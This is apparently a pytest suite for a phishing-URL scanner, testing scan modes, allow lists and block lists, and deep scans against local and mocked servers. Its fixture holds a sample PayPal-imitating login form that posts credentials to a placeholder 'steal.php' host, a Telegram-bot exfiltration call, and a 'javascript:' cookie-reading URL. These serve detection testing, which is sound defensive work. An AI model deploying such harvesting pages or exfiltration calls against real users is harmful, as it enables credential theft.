"""Engine behaviour plus end-to-end scans (real local servers and fully mocked 'internet')."""

from __future__ import annotations

import socket

import httpx
import pytest

from phishhunter.analyzers import AnalyzerSkipped
from phishhunter.core.context import Services
from phishhunter.core.engine import Scanner, default_analyzers
from phishhunter.core.models import Verdict
from phishhunter.core.options import ScanOptions
from tests.helpers import Site, page, redirect
from tests.test_fetcher import StaticDns

PHISH_HTML = """<html><head><title>PayPal - Log in</title></head><body><img alt="PayPal" src="/paypal-logo.png">
<form action="http://203.0.113.9/steal.php" method="post"><input name="email"><input type="password" name="password"></form>
<script>fetch('https://api.telegram.org/bot1:AA/sendMessage')</script></body></html>"""


def verdict_of(result):
    return result.verdict


def test_fast_mode_never_touches_the_network(rules, monkeypatch):
    def forbidden(*args, **kwargs):
        raise AssertionError("network used in fast mode")

    monkeypatch.setattr(socket.socket, "connect", forbidden)
    monkeypatch.setattr(socket, "getaddrinfo", forbidden)
    result = Scanner(ScanOptions(mode="fast"), rules).scan("https://paypal.com.secure-login.xyz/verify")
    assert result.status == "ok" and result.verdict is Verdict.HIGH and result.fetch is None and not result.hosts
    assert {a.name: a.status for a in result.analyzers}["network_tls_dns"] == "skipped"


def test_offline_flag_overrides_deep_mode(rules, monkeypatch):
    monkeypatch.setattr(socket.socket, "connect", lambda *a, **k: (_ for _ in ()).throw(AssertionError("network")))
    result = Scanner(ScanOptions(mode="deep", offline=True), rules).scan("http://paypa1.com/login")
    assert result.status == "ok" and result.fetch is None


@pytest.mark.parametrize("raw", ["", "   ", "http://", "http://a b.com", "x" * 9000])
def test_invalid_input_is_an_error_result_not_an_exception(rules, raw):
    result = Scanner(ScanOptions(), rules).scan(raw)
    assert result.status == "error" and result.error and result.verdict is None and result.score == 0


def test_dangerous_and_unsupported_schemes(rules):
    scanner = Scanner(ScanOptions(), rules)
    js = scanner.scan("javascript:alert(document.cookie)")
    assert js.status == "ok" and js.verdict is Verdict.HIGH and js.findings[0].rule_id == "url.scheme.dangerous"
    ftp = scanner.scan("ftp://files.example.com/a")
    assert ftp.status == "error" and "http" in ftp.error


def test_analyzer_crash_is_isolated(rules):
    class Broken:
        name, needs_network = "broken", False

        def analyze(self, ctx):
            raise RuntimeError("kaboom " + "x" * 500)

    class Skipper:
        name, needs_network = "skipper", False

        def analyze(self, ctx):
            raise AnalyzerSkipped("not today")

    analyzers = [Broken(), Skipper(), *default_analyzers()[:2]]
    result = Scanner(ScanOptions(), rules, analyzers=analyzers).scan("http://paypa1.com/login")
    states = {a.name: a for a in result.analyzers}
    assert states["broken"].status == "error" and "RuntimeError" in states["broken"].detail and len(states["broken"].detail) < 200
    assert states["skipper"].status == "skipped" and states["url_structure"].status == "ok"
    assert result.verdict is not None and result.score > 0


def test_allowlist_relaxes_heuristics(rules, tmp_path):
    allow = tmp_path / "allow.txt"
    allow.write_text("secure-login-portal.example.com\n")
    url = "https://secure-login-portal.example.com/account/verify"
    plain = Scanner(ScanOptions(), rules).scan(url)
    trusted = Scanner(ScanOptions(allowlists=(allow,)), rules).scan(url)
    assert trusted.trusted and trusted.score < plain.score and any("Allow-listed" in n for n in trusted.notes)


def test_blocklist_forces_high(rules, tmp_path):
    block = tmp_path / "b.txt"
    block.write_text("harmless-looking.example\n")
    result = Scanner(ScanOptions(blocklists=(block,)), rules).scan("https://harmless-looking.example/")
    assert result.verdict is Verdict.HIGH and result.findings[0].rule_id == "intel.blocklist"


def test_scan_many_keeps_order_and_reports_progress(rules):
    urls = ["https://www.google.com/", "http://paypa1.com/login", "not a url at all ::", "https://github.com/login"]
    seen = []
    results = Scanner(ScanOptions(), rules).scan_many(urls, workers=3, on_result=lambda i, r: seen.append(i))
    assert [r.input for r in results] == urls and sorted(seen) == [0, 1, 2, 3]
    assert [r.status for r in results] == ["ok", "ok", "error", "ok"]
    assert results[1].verdict.rank > results[0].verdict.rank


def test_result_metadata(rules):
    result = Scanner(ScanOptions(), rules).scan("hxxps://paypa1[.]com/login")
    assert result.url == "https://paypa1.com/login" and result.timestamp.endswith("+00:00") and result.recommendation
    assert any("defanged" in n for n in result.notes) and result.impersonated_brands == ["paypal"]
    assert "paypal.com" in result.recommendation


# ---- end-to-end against local servers ------------------------------------------------------------------------


@pytest.fixture
def lab():
    routes = {
        "/": lambda h: page(h, "<html><title>My Blog</title><a href='/about'>About</a><form action='/search'><input name=q></form></html>"),
        "/short": lambda h: redirect(h, "/phish"),
        "/phish": lambda h: page(h, PHISH_HTML),
        "/bin": lambda h: page(h, "MZ", ctype="application/octet-stream"),
    }
    site = Site(routes)
    yield site
    site.stop()


def test_deep_scan_of_benign_local_page(rules, lab, lab_options):
    result = Scanner(lab_options(), rules).scan(lab.url("/"))
    assert result.verdict is Verdict.LOW and result.fetch.final_status == 200
    assert result.page.title == "My Blog" and result.page.forms == 1
    assert {a.name: a.status for a in result.analyzers}["html_content"] == "ok"


def test_deep_scan_follows_redirect_and_finds_credential_harvester(rules, lab, lab_options):
    result = Scanner(lab_options(), rules).scan(lab.url("/short"))
    ids = {f.rule_id for f in result.findings}
    assert {"html.form.cross_domain", "html.brand.impersonation", "html.exfil.endpoint", "net.redirect.cross_domain"} & ids >= {
        "html.form.cross_domain", "html.brand.impersonation", "html.exfil.endpoint"}
    assert result.final_url.endswith("/phish") and len(result.fetch.chain) == 2
    assert result.verdict.rank >= Verdict.MEDIUM.rank and "paypal" in result.impersonated_brands
    assert result.page.external_form_hosts == ["203.0.113.9"]


def test_download_link_is_detected_without_downloading(rules, lab, lab_options):
    result = Scanner(lab_options(), rules).scan(lab.url("/bin"))
    assert any(f.rule_id == "net.content.download" for f in result.findings) and result.fetch.body == b""


def test_mocked_internet_phishing_scan_reaches_high(rules):
    """Brand look-alike domain + hostile page, entirely through injected DNS/transport (no real network)."""

    def handler(request: httpx.Request) -> httpx.Response:
        assert request.url.host == "93.184.216.34" and request.headers["host"] == "secure-paypa1-login.example"
        return httpx.Response(200, headers={"content-type": "text/html"}, content=PHISH_HTML.encode())

    services = Services(dns_factory=lambda opts: StaticDns({"secure-paypa1-login.example": ["93.184.216.34"]}),
                        transport=httpx.MockTransport(handler))
    options = ScanOptions(mode="deep", rdap=False, intel=False, env={})
    result = Scanner(options, rules, services=services).scan("http://secure-paypa1-login.example/signin")
    assert result.verdict is Verdict.HIGH and result.score >= 75
    categories = {f.category for f in result.findings if f.weight >= 10}
    assert {"domain", "content"} <= categories
    assert "paypal" in result.impersonated_brands and "paypal.com" in result.recommendation


def test_scan_never_raises_on_dns_failure(rules):
    services = Services(dns_factory=lambda opts: StaticDns({}))
    result = Scanner(ScanOptions(mode="deep", rdap=False, intel=False, env={}), rules, services=services).scan("http://does-not-exist.example/")
    assert result.status == "ok" and result.fetch.error and "DNS" in result.fetch.error
